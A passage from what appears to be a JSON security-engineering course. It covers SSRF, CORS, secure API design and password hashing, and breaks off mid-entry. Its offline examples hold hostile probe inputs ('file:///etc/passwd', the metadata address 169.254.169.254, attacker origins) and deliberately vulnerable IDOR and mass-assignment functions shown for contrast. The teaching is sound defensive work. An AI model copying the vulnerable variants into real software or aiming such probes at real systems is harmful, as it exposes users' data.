    "explanation": "**Server-side request forgery (SSRF)** is when your server makes an outbound request to a URL (or host) that an outsider controls. Because the request comes from inside your network, it can reach things the attacker cannot: `localhost` admin ports, databases, internal services, and **cloud metadata endpoints** such as the link-local address `169.254.169.254`, which on some setups hands out the instance's temporary credentials.\n\nWhy simple fixes fail: a blocklist of the string `localhost` misses `127.0.0.1`, `0.0.0.0`, IPv6 `[::1]`, IPv4-mapped IPv6 `[::ffff:10.0.0.5]`, decimal or hex forms of an IP, and **DNS names that resolve to internal addresses**. **DNS rebinding** returns a public IP at check time and an internal IP at connect time.\n\nA defensible design layers controls:\n- **Allow-list** the destination hosts or domains when the set is known; it is the strongest control.\n- **https only**, no `file:`, `gopher:`, `ftp:`.\n- **Resolve the hostname yourself, check every returned address** against private, loopback, link-local, reserved and metadata ranges, then **connect to that checked IP** (pin it), sending the original name in `Host` and TLS SNI.\n- **Disable redirects, or re-validate each hop** with the same checks.\n- **Timeouts and size caps** on the fetcher.\n- **Network isolation**: run the fetcher in a segment with egress rules that cannot reach internal ranges, and require IMDSv2 (session-token metadata access) on AWS instances so a simple GET is not enough.\n\n**What actually goes wrong in production**\n- *Validate, then fetch*: the check resolves DNS once and the HTTP library resolves again, so rebinding slips through. Pin the checked IP.\n- *Redirect to internal*: the allowed host redirects, or an open redirect on it is abused. Turn redirects off or re-check every hop.\n- *Metadata reachable*: the fetcher runs on a cloud VM with a powerful role. Block link-local egress, enforce IMDSv2, and give the role the least privilege so credential theft is low value.",
    "analogy": "You hold a key card to the whole office. A stranger at the desk asks you to read what is on the manager's desk and report back. SSRF defence is deciding which rooms you visit for strangers, before you walk.",
    "examples": [
      {
        "title": "Classify URLs: scheme and resolved-IP checks (runnable, offline)",
        "language": "python",
        "code": "import ipaddress\nfrom urllib.parse import urlparse\n\ndef host_is_blocked(host):\n    try:\n        address = ipaddress.ip_address(host)\n    except ValueError:\n        return False\n    if address.version == 6 and address.ipv4_mapped:\n        address = address.ipv4_mapped\n    return (address.is_private or address.is_loopback or address.is_link_local\n            or address.is_reserved or address.is_multicast or address.is_unspecified)\n\ndef check_url(url):\n    parts = urlparse(url)\n    if parts.scheme != \"https\":\n        return \"reject: scheme \" + repr(parts.scheme)\n    if not parts.hostname:\n        return \"reject: no host\"\n    if host_is_blocked(parts.hostname):\n        return \"reject: internal address\"\n    return \"ok\"\n\nfor url in [\"https://8.8.8.8/hook\", \"http://8.8.8.8/hook\", \"https://127.0.0.1/admin\",\n            \"https://169.254.169.254/latest/meta-data/\", \"https://10.0.0.5:8443/\",\n            \"https://[::1]/\", \"https://[::ffff:10.0.0.5]/\", \"file:///etc/passwd\"]:\n    print(url.ljust(46), check_url(url))",
        "explanation": "Pure standard library, no network. Non-https schemes and private, loopback, link-local, reserved or IPv4-mapped internal IPs are rejected. For real hostnames, run the same check on every address the DNS lookup returns.",
        "walkthrough": [
          {
            "code": "ipaddress.ip_address(host)",
            "explanation": "Parses literal IPs in every standard form, including IPv6, instead of matching strings. A name like example.com raises ValueError and is handled by the DNS step in real code."
          },
          {
            "code": "address.is_private or address.is_loopback or ...",
            "explanation": "The library knows the reserved ranges, including 169.254.0.0/16 where cloud metadata lives."
          },
          {
            "code": "if parts.scheme != \"https\"",
            "explanation": "Allow-list the scheme first; file: and other schemes never reach the network layer."
          },
          {
            "code": "for url in [...]: print(url.ljust(46), check_url(url))",
            "explanation": "Only the public https address passes. Each internal or odd-scheme URL gets a specific rejection reason."
          }
        ]
      },
      {
        "title": "Time-of-check versus time-of-use: DNS rebinding (failure case, simulated)",
        "language": "python",
        "code": "import ipaddress\n\nanswers = iter([[\"93.184.216.34\"], [\"169.254.169.254\"]])\n\ndef resolve(host):\n    return next(answers)\n\ndef is_public(ip):\n    return ipaddress.ip_address(ip).is_global\n\ndef fetch_vulnerable(host):\n    if not all(is_public(ip) for ip in resolve(host)):\n        return \"blocked\"\n    connected_to = resolve(host)[0]\n    return \"connected to \" + connected_to\n\ndef fetch_pinned(host):\n    ips = resolve(host)\n    if not all(is_public(ip) for ip in ips):\n        return \"blocked\"\n    return \"connected to \" + ips[0] + \" with Host: \" + host\n\nprint(\"check then re-resolve:\", fetch_vulnerable(\"rebind.example\"))\nanswers = iter([[\"93.184.216.34\"], [\"169.254.169.254\"]])\nprint(\"resolve once, pinned :\", fetch_pinned(\"rebind.example\"))\nanswers = iter([[\"169.254.169.254\"]])\nprint(\"internal answer      :\", fetch_pinned(\"evil.example\"))",
        "explanation": "A fake resolver answers with a public IP first and the metadata IP second, as a rebinding attacker would. Re-resolving after the check connects to the internal address; pinning the checked IP does not. Simulation only: no sockets are opened."
      }
    ],
    "howItWorks": "1. The user supplies a URL. The server parses it and checks scheme, port and (if you have one) the host allow-list.\n2. It resolves the name to all IPs and rejects the request if any is internal.\n3. It connects to the checked IP directly, with the original host in the Host header and TLS server name, with a short timeout and a response size cap.\n4. Redirects are off, or each Location goes back through steps 1 to 3.",
    "whyItExists": "Many features legitimately need the server to fetch a URL a user gave it, and servers usually sit in a trusted network position. Cloud metadata services and internal admin endpoints were built assuming only trusted local callers, so SSRF turns a convenience feature into a way across that boundary.",
    "whenToUse": "Apply these defences to every feature that takes a URL or hostname and fetches it server-side: webhooks, imports, previews, document and image processing, and redirects.",
    "whenNotToUse": "If the feature works without a server fetch (let the browser load the image, or have the customer push data to you), do that instead. A host allow-list beats any blocklist.",
    "commonMistakes": [
      "Blocking by hostname string (`localhost`, `127.0.0.1`) and missing decimal IPs, IPv6, IPv4-mapped forms and DNS names that resolve internally.",
      "Validating the URL, then letting the HTTP client resolve it again, which allows DNS rebinding.",
      "Following redirects automatically, so an allowed or open-redirect host forwards the request inside.",
      "Returning upstream bodies or distinct error messages, which leaks data and enables port scanning.",
      "Running the fetcher with a broad cloud role and metadata access."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "List ten ways to write an address that means \"this machine\" or \"an internal host\" (127.0.0.1, 0.0.0.0, [::1], decimal form, mapped IPv6, a DNS name pointing to 10.x, and so on). Say which a string blocklist would miss."
      },
      {
        "difficulty": "Medium",
        "prompt": "Extend the URL checker with a 443-only port rule and a host allow-list mode. Write table-driven offline tests with at least 15 URLs, including hostile ones."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: a webhook-delivery service that validates URLs, resolves and pins IPs at send time, disables redirects, caps size and time, and logs failures without exposing detail to the customer."
      },
      {
        "difficulty": "Hard",
        "prompt": "In a local sandbox with a fake internal HTTP service and a stub metadata server on localhost, break your fetcher on purpose: redirect to the internal port, a rebinding resolver, an IPv6 mapped address, slow responses and huge bodies. Fix each and keep the tests."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page SSRF design note: allowed destinations, the check pipeline, egress rules, metadata hardening, what is logged and the release test cases."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What is SSRF and why is it dangerous in cloud environments?",
        "answer": "The attacker makes your server send requests to a destination they choose. The server can reach internal services and the instance metadata endpoint, which may expose temporary cloud credentials."
      },
      {
        "question": "Why is blocking localhost and private IP strings not enough?",
        "answer": "The same address has many spellings (decimal, hex, IPv6, IPv4-mapped), hostnames can resolve to internal IPs, and redirects or DNS rebinding change the destination after the check. Resolve, check every IP with a parsed-address library, and pin the connection."
      },
      {
        "question": "What is DNS rebinding and how do you defend against it?",
        "answer": "The attacker's DNS answers with a public IP when you validate and an internal IP when you connect. The defence is to resolve once, validate, and connect to that exact IP instead of resolving again, plus network egress rules that block internal ranges regardless."
      },
      {
        "question": "How do you handle redirects in a URL fetcher?",
        "answer": "Best is to disable them for features like webhooks. If needed, follow a small fixed number and run the full validation (scheme, resolve, IP check, pin) on every hop, so an allowed host cannot bounce you to an internal target."
      },
      {
        "question": "A customer wants to register arbitrary webhook URLs. How do you make that safe?",
        "answer": "Require https, validate at registration and again at send time, resolve and pin IPs, disable redirects, cap time and size, and send from an egress-restricted segment. Return generic errors and show status only."
      },
      {
        "question": "What cloud-side hardening reduces the impact of an SSRF bug?",
        "answer": "Require session-token metadata access (IMDSv2 on AWS) so a simple GET cannot read credentials, restrict the instance role to least privilege, and block link-local egress from the fetcher. Practice varies by provider, but the idea is the same: make a successful SSRF low value."
      }
    ],
    "relatedTopics": [
      "owasp-top-10",
      "secure-api-design",
      "least-privilege-permissions",
      "threat-modeling",
      "cors"
    ],
    "keywords": [
      "SSRF",
      "metadata endpoint",
      "DNS rebinding",
      "webhook security",
      "allow-list",
      "IMDSv2",
      "egress filtering"
    ]
  },
  {
    "id": "cors",
    "title": "CORS",
    "level": "intermediate",
    "description": "Phase 7 (Security engineering): the browser rule that decides which sites may read your API's responses, and how to configure it without opening holes.",
    "explanation": "The browser enforces the **same-origin policy**: a page loaded from one **origin** (scheme + host + port) may not read responses from a different origin. Without it, any website you visit could use your logged-in cookies to read your bank's pages. **Cross-Origin Resource Sharing (CORS)** is the controlled escape hatch: the server of the *other* origin opts in with response headers such as `Access-Control-Allow-Origin`.\n\nThe mental model that prevents most confusion:\n- CORS protects **users' browsers**, not your server. curl, scripts and other servers ignore it entirely, so it is never access control.\n- The request usually still **reaches your server and runs**. CORS only decides whether the browser lets the page's JavaScript *read the response*. A blocked cross-origin POST may already have changed data.\n- It is not authentication. Protect data with real auth; CORS only limits which web pages can use a user's browser as a proxy.\n\nA **simple request** (GET/HEAD/form-style POST) is sent straight away and the browser then checks the response headers. Anything else (a JSON `Content-Type`, an `Authorization` header, PUT/DELETE) triggers a **preflight**: the browser first sends `OPTIONS` and only sends the real request if the answer allows it.\n\nCredentials are the sharp edge. For cookies or HTTP auth to be sent cross-origin the page must opt in (`credentials: \"include\"`) and the server must answer with `Access-Control-Allow-Credentials: true` and a **specific** origin: `*` is rejected with credentials. Add `Vary: Origin` so caches do not serve one origin's answer to another.\n\n**What actually goes wrong in production:**\n1. **Reflecting the request Origin** (or a sloppy `startsWith`/`includes`/regex check) together with credentials: any attacker site can then read logged-in users' data. Fix: exact match against a configured allow-list, and treat the `null` origin as untrusted.\n2. **Preflight fails with a 401/404/redirect.** `OPTIONS` carries no credentials, so auth middleware that runs first rejects it. Fix: answer preflight before auth, and send CORS headers on error responses too, or a real 500 shows up as an opaque CORS error.\n3. **A CDN serves the wrong header** because `Vary: Origin` is missing, so the second site fails intermittently. Fix: add `Vary`.",
    "analogy": "A building's front desk keeps a guest list of other companies whose employees may read the lobby noticeboard. It does nothing about someone who walks around the side door with a ladder, which is why it is not a lock.",
    "examples": [
      {
        "title": "An allow-list that emits the right headers, including preflight (runnable with node)",
        "language": "javascript",
        "code": "const allowed = new Set([\"https://app.example.com\"]);\n\nfunction corsHeaders(origin, method) {\n  if (!allowed.has(origin)) return {};\n  const headers = {\n    \"Access-Control-Allow-Origin\": origin,\n    \"Vary\": \"Origin\",\n  };\n  if (method === \"OPTIONS\") {\n    headers[\"Access-Control-Allow-Methods\"] = \"GET, POST\";\n    headers[\"Access-Control-Allow-Headers\"] = \"Content-Type, Authorization\";\n    headers[\"Access-Control-Max-Age\"] = \"600\";\n  }\n  return headers;\n}\n\nconsole.log(corsHeaders(\"https://app.example.com\", \"GET\"));\nconsole.log(corsHeaders(\"https://app.example.com\", \"OPTIONS\"));\nconsole.log(corsHeaders(\"https://evil.test\", \"GET\"));\nconsole.log(corsHeaders(undefined, \"GET\"));",
        "explanation": "A pure function from (origin, method) to response headers, so it is easy to test. Unlisted origins get no CORS headers, so the browser blocks the read while curl is unaffected. Run this before auth.",
        "walkthrough": [
          {
            "code": "if (!allowed.has(origin)) return {};",
            "explanation": "Unknown or absent Origin: send no CORS headers. The request is not rejected; the browser simply will not expose the response to that page."
          },
          {
            "code": "\"Access-Control-Allow-Origin\": origin,\n\"Vary\": \"Origin\",",
            "explanation": "Echo only an origin you already approved, and tell caches the answer depends on the Origin request header."
          },
          {
            "code": "console.log(corsHeaders(\"https://evil.test\", \"GET\"));",
            "explanation": "A stranger gets an empty object. Run it and compare the four outputs."
          }
        ]
      },
      {
        "title": "Failure case: why sloppy origin checks leak data (runnable with node)",
        "language": "javascript",
        "code": "const allowedHost = \"https://app.example.com\";\nconst allowed = new Set([allowedHost]);\n\nconst weakChecks = {\n  startsWith: (origin) => origin.startsWith(allowedHost),\n  includes: (origin) => origin.includes(\"example.com\"),\n  reflectAll: () => true,\n};\nconst strictCheck = (origin) => allowed.has(origin);\n\nconst attackers = [\n  \"https://app.example.com.evil.test\",\n  \"https://evilexample.com\",\n  \"null\",\n  \"https://evil.test\",\n];\n\nfor (const origin of attackers) {\n  const weak = Object.entries(weakChecks)\n    .filter(([, check]) => check(origin))\n    .map(([name]) => name);\n  console.log(origin.padEnd(36), \"weak passes:\", weak.join(\",\") || \"-\", \"| strict:\", strictCheck(origin));\n}",
        "explanation": "These weak checks are common. startsWith and includes accept look-alike domains; reflecting accepts all. With credentials, any of them lets a hostile page read a victim's responses. Only the exact-match Set rejects all four. This runs on local strings only."
      }
    ],
    "howItWorks": "Flow for a JSON POST with an `Authorization` header from `https://app.example.com` to `https://api.example.com`: (1) browser sends `OPTIONS` with `Origin` and the requested method/headers; (2) server replies 204 with `Allow-Origin`, `Allow-Methods`, `Allow-Headers`; (3) browser caches that, then sends the real POST with `Origin`; (4) server runs it and replies with `Allow-Origin` again; (5) browser exposes the response to the page, or hides it and logs a CORS error.",
    "diagram": "Page(app.example.com)        Browser              API(api.example.com)\n   | fetch(POST, JSON, Auth)    |                      |\n   |--------------------------->| OPTIONS + Origin     |\n   |                            |--------------------->|\n   |                            |<-- 204 Allow-* ------|\n   |                            | POST + Origin        |\n   |                            |--------------------->|\n   |                            |<-- 200 + Allow-Origin|\n   |<-- response (or CORS err) -|                      |",
    "whyItExists": "Browsers automatically attach cookies to requests, so without the same-origin policy any site could read a user's data from every other site they are logged into. CORS lets APIs deliberately share with chosen web apps. The alternative is same-origin deployment or a server-side proxy.",
    "whenToUse": "Configure CORS when a browser app on one origin calls an API on another, for example a SPA on app.example.com and an API on api.example.com, or a customer's portal embedding your widget's API.",
    "whenNotToUse": "Prefer serving the frontend and API from one origin (a reverse proxy routing /api) and you need no CORS at all. Do not use CORS to restrict who can call a server-to-server or public API; use authentication, API keys and rate limits.",
    "commonMistakes": [
      "Treating CORS as access control; curl ignores it.",
      "Using `Allow-Origin: *` with credentials (browsers reject it), or the \"fix\" of reflecting any origin, which is the vulnerability.",
      "Reflecting the Origin header back (or using startsWith/includes/regex without anchors) with `Allow-Credentials: true`, which lets any attacker site read authenticated responses.",
      "Forgetting `Vary: Origin`, so a CDN caches one origin's header and serves it to others.",
      "Putting auth middleware before CORS so preflight OPTIONS gets a 401, or omitting CORS headers on error responses so the real error is masked."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "Draw the preflight flow for a PUT with a JSON body. Label which responses need CORS headers."
      },
      {
        "difficulty": "Medium",
        "prompt": "Wrap corsHeaders in a node:http server and call it with http.request using different Origin values."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: a notes SPA on one local port and its API on another, working with cookies: Allow-Credentials, exact origin, Vary, preflight before auth."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: switch to origin reflection and read a response from a second local origin; then test look-alike origins, error responses without headers, and a cache without Vary."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page CORS runbook: where the allow-list lives, who adds origins, how to debug a CORS error in the Network tab, and the headers each response type needs."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What is CORS and what does it protect?",
        "answer": "It is a browser mechanism that relaxes the same-origin policy so a server can allow specific other origins to read its responses. It protects users' browsers from hostile pages reading their authenticated data. It does not protect the server, and non-browser clients ignore it."
      },
      {
        "question": "A browser shows a CORS error but the server logs show success. Why?",
        "answer": "The browser checks CORS after the response arrives, so the server ran the request, and a write may have happened. Fix the headers for the browser; protect writes with real auth and CSRF defences."
      },
      {
        "question": "Why can't I use `*` with cookies?",
        "answer": "With credentials the browser requires an explicit origin and Allow-Credentials true, because a wildcard would let any site read personalised responses. The correct approach is an allow-list with an exact-match lookup and Vary: Origin."
      },
      {
        "question": "Preflight returns 401 for your API. What do you check?",
        "answer": "OPTIONS carries no Authorization or cookies, so auth middleware before the CORS handler rejects it. Move CORS (or an OPTIONS short-circuit) ahead of auth, and also check gateways and proxies that might strip or block OPTIONS."
      },
      {
        "question": "A customer wants their site to call your API from the browser. How do you handle it safely?",
        "answer": "Add their exact origin to a config-driven allow-list, avoid wildcards and regexes, and prefer tokens in headers over ambient cookies. Test with their staging origin."
      },
      {
        "question": "Does CORS stop CSRF?",
        "answer": "No. A cross-site form post is a simple request that is sent with cookies regardless, and CORS only affects who reads the response. Use SameSite cookies, CSRF tokens or custom-header checks for CSRF."
      }
    ],
    "keywords": [
      "cors",
      "same-origin policy",
      "preflight",
      "Access-Control-Allow-Origin",
      "credentials",
      "Vary: Origin",
      "OPTIONS"
    ],
    "relatedTopics": [
      "csrf",
      "authentication-vs-authorization",
      "secure-api-design",
      "cross-site-scripting"
    ]
  },
  {
    "id": "secure-api-design",
    "title": "Secure API design",
    "level": "intermediate",
    "description": "Phase 7 (Security engineering): habits that make an API hard to misuse, from object-level authorization and validation to limits and safe errors.",
    "explanation": "A secure API assumes every request is hostile or buggy, including ones from your own mobile app, because the client is under the caller's control. Security is a handful of repeatable checks on every route, not a later feature. The OWASP API Security Top 10 is the common checklist.\n\nThe checks, in the order a request meets them:\n1. **Transport and identity**: HTTPS only; **authenticate** every non-public route.\n2. **Limits**: cap body size, page size and request rate (rate limits per user and per IP) before doing expensive work.\n3. **Validate** input against a strict schema: types, ranges, lengths, allowed values, and **reject unknown fields**.\n4. **Authorize at the object level**: confirm *this caller* may touch *this record*, not merely that they are logged in.\n5. **Shape the output**: return an explicit list of fields, never a database row serialised wholesale.\n6. **Fail safely**: consistent errors that help the caller but leak no stack traces, SQL or internal ids.\n\nTwo bugs cause many API breaches. **BOLA/IDOR** (broken object-level authorization): `GET /notes/42` returns the note to anyone logged in, so changing the number reads someone else's data. **Mass assignment**: the handler copies the request body onto the model, so a caller sends `{\"role\": \"admin\"}` or `{\"ownerId\": \"x\"}` and changes fields they should never control. Both are fixed by the habits above: ownership checks on every lookup, and an explicit allow-list of writable fields.\n\nAlso: parameterised queries only, secrets out of URLs and logs, deny by default, and centralise authorization so one forgotten route cannot skip it.\n\n**What actually goes wrong in production:**\n1. **IDOR found by a customer's security team**: sequential ids plus a missing owner check. Fix the lookup to include the tenant/owner, return 404 (not 403) for other people's objects, add a test that user A cannot read B's record on every route.\n2. **A log line contains a token or password** because whole request bodies were logged. Fix: redact sensitive fields in the logger; log ids, not payloads.\n3. **An unbounded list or upload endpoint** takes the service down when one client requests everything or posts 2 GB. Fix: max page size, body size limits and timeouts at the gateway and in the app, plus per-key rate limits.",
    "analogy": "A shop counter with a window: customers ask for specific items by name, the clerk checks whether each item is theirs, and nobody walks into the stockroom or tells the clerk to change the price tags.",
    "examples": [
      {
        "title": "Strict validation and a shaped response (runnable with node)",
        "language": "javascript",
        "code": "const notes = new Map();\nlet nextId = 1;\n\nfunction parseCreateNote(body) {\n  if (typeof body !== \"object\" || body === null || Array.isArray(body)) return { error: \"body must be an object\" };\n  const extra = Object.keys(body).filter((key) => key !== \"title\");\n  if (extra.length) return { error: \"unknown fields: \" + extra.join(\",\") };\n  if (typeof body.title !== \"string\" || body.title.length < 1 || body.title.length > 100) {\n    return { error: \"title must be a string of 1-100 chars\" };\n  }\n  return { value: { title: body.title } };\n}\n\nfunction createNote(userId, body) {\n  const parsed = parseCreateNote(body);\n  if (parsed.error) return { status: 400, body: { error: parsed.error } };\n  const note = { id: nextId++, ownerId: userId, internalFlag: \"x\", ...parsed.value };\n  notes.set(note.id, note);\n  return { status: 201, body: { id: note.id, title: note.title } };\n}\n\nconsole.log(createNote(\"alice\", { title: \"groceries\" }));\nconsole.log(createNote(\"alice\", { title: \"x\", ownerId: \"bob\" }));\nconsole.log(createNote(\"alice\", { title: 42 }));\nconsole.log(createNote(\"alice\", [1, 2]));",
        "explanation": "Hand-written to stay dependency free; in a real project use a schema library such as zod or Ajv. The owner comes from the authenticated user, never the body, and the response lists chosen fields, so internalFlag and ownerId never leave.",
        "walkthrough": [
          {
            "code": "if (typeof body !== \"object\" || body === null || Array.isArray(body))",
            "explanation": "Check the shape first. JSON can legally be null, an array or a number, and each would crash naive code."
          },
          {
            "code": "const extra = Object.keys(body).filter((key) => key !== \"title\");",
            "explanation": "Reject unknown fields instead of ignoring them, so a caller probing for ownerId or role gets a clear 400."
          },
          {
            "code": "ownerId: userId",
            "explanation": "Server-controlled fields come from the session, not the request."
          }
        ]
      },
      {
        "title": "Failure case: IDOR and mass assignment, vulnerable vs fixed (runnable with node)",
        "language": "javascript",
        "code": "const notes = new Map([\n  [1, { id: 1, ownerId: \"alice\", title: \"alice secret\" }],\n  [2, { id: 2, ownerId: \"bob\", title: \"bob secret\" }],\n]);\n\nfunction getNoteVulnerable(user, id) {\n  const note = notes.get(id);\n  return note ? { status: 200, body: note } : { status: 404 };\n}\n\nfunction getNoteFixed(user, id) {\n  const note = notes.get(id);\n  if (!note || note.ownerId !== user) return { status: 404, body: { error: \"not found\" } };\n  return { status: 200, body: { id: note.id, title: note.title } };\n}\nfunction updateNoteVulnerable(note, patch) {\n  return Object.assign(note, patch);\n}\nfunction updateNoteFixed(note, patch) {\n  if (typeof patch.title === \"string\") note.title = patch.title.slice(0, 100);\n  return note;\n}\n\nconsole.log(\"vulnerable:\", getNoteVulnerable(\"alice\", 2));\nconsole.log(\"fixed own :\", getNoteFixed(\"alice\", 1));\nconsole.log(\"fixed bob :\", getNoteFixed(\"alice\", 2));\nconsole.log(\"mass assign vulnerable:\", updateNoteVulnerable({ ...notes.get(1) }, { ownerId: \"mallory\" }));\nconsole.log(\"mass assign fixed     :\", updateNoteFixed({ ...notes.get(1) }, { ownerId: \"mallory\", title: \"ok\" }));",
        "explanation": "The vulnerable getter returns Bob's note to Alice. The fixed one scopes to the owner and returns the same 404 for missing and foreign records. The vulnerable update copies caller fields onto the record and lets ownerId change; the fixed one writes only title. All local data."
      }
    ],
    "howItWorks": "Treat the request path as a pipeline of gates, cheapest first: TLS, authentication, rate and size limits, schema validation, authorization against the specific object, business logic, then output shaping. A request must clear each gate; a failure stops it there with a safe, uniform error.",
    "whyItExists": "APIs are directly callable by anyone with a token, so the UI is not a security boundary. Most breaches are boring (a missing owner check, an over-broad response) rather than clever. A consistent pipeline makes the secure path the default.",
    "whenToUse": "Apply it to every endpoint you expose, and especially to the ones you build for a customer's integration, where you cannot control the callers and a leak is a contractual problem.",
    "whenNotToUse": "Do not push everything into the app: coarse protections like TLS, WAF rules and rate limits belong at the gateway, and identity belongs with an identity provider.",
    "commonMistakes": [
      "Checking that the user is logged in but not that the object belongs to them (BOLA/IDOR), especially on nested routes like /orgs/1/invoices/9.",
      "Binding the request body straight onto a model or ORM object (mass assignment), so callers can set role, ownerId or price.",
      "Returning whole rows and filtering in the frontend; hashes, internal ids and flags leak in the JSON.",
      "Returning 403 vs 404 differently for \"exists but not yours\", which lets attackers enumerate valid ids; also leaking stack traces in errors.",
      "No limits: unbounded page size, body size, or request rate per credential."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "Classify these as BOLA, mass assignment, missing rate limit or excessive data exposure: a user changes /orders/5 to /orders/6; a PATCH accepts isAdmin; an endpoint returns password hashes; login allows unlimited attempts."
      },
      {
        "difficulty": "Medium",
        "prompt": "Add a PATCH /notes/:id handler with writable-field allow-list, title check and owner check; print results for valid, foreign and malformed calls."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: a small multi-tenant invoices API with node:http. Add authentication stub, per-tenant scoping on every lookup, page-size cap, 100 KB body cap and a uniform error shape."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: a test matrix calling every route as user A against B's ids, with extra fields, oversize bodies, wrong types and rapid requests. Fix what it finds."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page API security checklist for your team: the gate order, required tests per route, logging redaction rules, and the review questions for a new endpoint."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What is BOLA/IDOR and how do you prevent it?",
        "answer": "A user can access another user's object by changing an id, because the server checks login but not ownership. Prevent it by scoping every query by the caller's identity or tenant, centralising authorization, and testing cross-user access on every route."
      },
      {
        "question": "What is mass assignment?",
        "answer": "Copying request fields onto a model so callers can set fields they should not, such as role or ownerId. Use an explicit allow-list or DTO of writable fields and take privileged values from the session or server logic."
      },
      {
        "question": "Why validate on the server if the UI already validates?",
        "answer": "The UI is not a trust boundary: anyone can call the API directly with crafted requests. Server validation enforces types, limits and unknown-field rejection, and protects downstream code and the database."
      },
      {
        "question": "Return 403 or 404 for someone else's resource?",
        "answer": "Commonly 404, so the API does not confirm the id exists. 403 is acceptable where users already know the resource exists. Pick one policy and apply it uniformly."
      },
      {
        "question": "A customer's penetration test reports 14 findings on your API. What do you do?",
        "answer": "Triage by exploitability and data exposed, fix the class of bug (a shared authorization layer) rather than each route, add regression tests, and report back with a timeline."
      },
      {
        "question": "Where do rate limits belong?",
        "answer": "At the gateway or edge for coarse per-IP protection, and in the app keyed per user, token or tenant for expensive operations such as login, exports and AI calls. Return 429 with Retry-After, and keep limits configurable."
      }
    ],
    "keywords": [
      "BOLA",
      "IDOR",
      "mass assignment",
      "input validation",
      "rate limiting",
      "OWASP API Top 10",
      "least data",
      "deny by default"
    ],
    "relatedTopics": [
      "authentication-vs-authorization",
      "owasp-top-10",
      "sql-injection",
      "tenant-isolation",
      "cors"
    ]
  },
  {
    "id": "password-hashing",
    "title": "Password hashing",
    "level": "beginner",
    "description": "Phase 7 (Security engineering): store passwords with a slow, salted hash so a database leak does not reveal them, and know when not to store them at all.",
    "explanation": "Databases leak: through SQL injection, stolen backups, a careless employee. If passwords are stored in plain text, every user is compromised at once, and since people reuse passwords, so are their accounts elsewhere. The defence is to store a **password hash**: the output of a one-way function. At login you hash what the user typed and compare. You can check a guess but never read the original.\n\nOrdinary hashes (MD5, SHA-1, SHA-256) are built to be **fast**, which is exactly wrong here: an attacker with the leaked table can try billions of guesses per second on a GPU. Password hashes are deliberately **slow and memory-hungry**: **Argon2id** (the commonly recommended default), **scrypt** and **bcrypt** are the standard choices, and PBKDF2 is acceptable where compliance requires it. Each has a **cost** parameter you tune so one hash takes tens to a few hundred milliseconds on your server. That is invisible to a user logging in, and ruinous for someone trying millions of guesses.\n\nA **salt** is random data (16 bytes or more) generated per password and stored with the hash. It guarantees that two users with the same password get different hashes, and defeats precomputed **rainbow tables** since the attacker must attack each hash separately. A salt is not secret. A **pepper** is an optional secret kept outside the database and mixed in.\n\nUse a maintained library and its encoded format (algorithm, cost and salt stored together), compare in constant time, and **upgrade** on login: if the stored cost is old, re-hash with the new one. bcrypt truncates input at 72 bytes.\n\n**What actually goes wrong in production:**\n1. **Login endpoint becomes a denial-of-service lever**: each attempt costs real CPU, so an attacker floods it. Fix: rate limit per account and IP, run hashing off the main event loop (the async version or a worker pool), and cap password length to a sane maximum.\n2. **A migration from an old fast hash**: you cannot re-hash without the plaintext. Fix: wrap the old hash inside the new one (hash the old hash) immediately, and upgrade to the pure form on next login.",
    "analogy": "A one-way paper shredder that turns the same sheet into the same confetti every time, but only after a slow, noisy process. You can check a guess by shredding it and comparing, but nobody can reassemble the original.",
    "examples": [
      {
        "title": "Salted scrypt hash and constant-time verify with only node:crypto",
        "language": "javascript",
        "code": "import { scryptSync, randomBytes, timingSafeEqual } from \"node:crypto\";\n\nconst N = 16384;\n\nfunction hashPassword(password) {\n  const salt = randomBytes(16);\n  const hash = scryptSync(password, salt, 32, { N });\n  return [\"scrypt\", N, salt.toString(\"base64\"), hash.toString(\"base64\")].join(\"$\");\n}\n\nfunction verifyPassword(password, stored) {\n  const [scheme, cost, saltB64, hashB64] = stored.split(\"$\");\n  if (scheme !== \"scrypt\") return false;\n  const expected = Buffer.from(hashB64, \"base64\");\n  const actual = scryptSync(password, Buffer.from(saltB64, \"base64\"), expected.length, { N: Number(cost) });\n  return timingSafeEqual(actual, expected);\n}\n\nconst first = hashPassword(\"correct horse battery\");\nconst second = hashPassword(\"correct horse battery\");\nconsole.log(first);\nconsole.log(\"same password, different hashes:\", first !== second);\nconsole.log(verifyPassword(\"correct horse battery\", first));\nconsole.log(verifyPassword(\"wrong guess\", first));",
        "explanation": "The stored string carries scheme, cost, salt and hash, so verification needs nothing else and the cost can change later. In real projects prefer Argon2id from a maintained library; scrypt is built in to Node and is a sound choice.",
        "walkthrough": [
          {
            "code": "scryptSync(password, salt, 32, { N })",
            "explanation": "The slow, memory-hard derivation. N is the cost. Use async scrypt in a server so the event loop is not blocked."
          },
          {
            "code": "[\"scrypt\", N, salt..., hash...].join(\"$\")",
            "explanation": "Store everything verification needs in one string, including the cost used."
          },
          {
            "code": "const [scheme, cost, saltB64, hashB64] = stored.split(\"$\");",
            "explanation": "At login, read the parameters back from the record, not from current config, so old hashes keep working."
          },
          {
            "code": "timingSafeEqual(actual, expected)",
            "explanation": "Compare in constant time so response timing does not leak how many bytes matched."
          }
        ]
      },
      {
        "title": "Failure case: why fast hashes fail, and upgrading cost on login (runnable with node)",
        "language": "javascript",
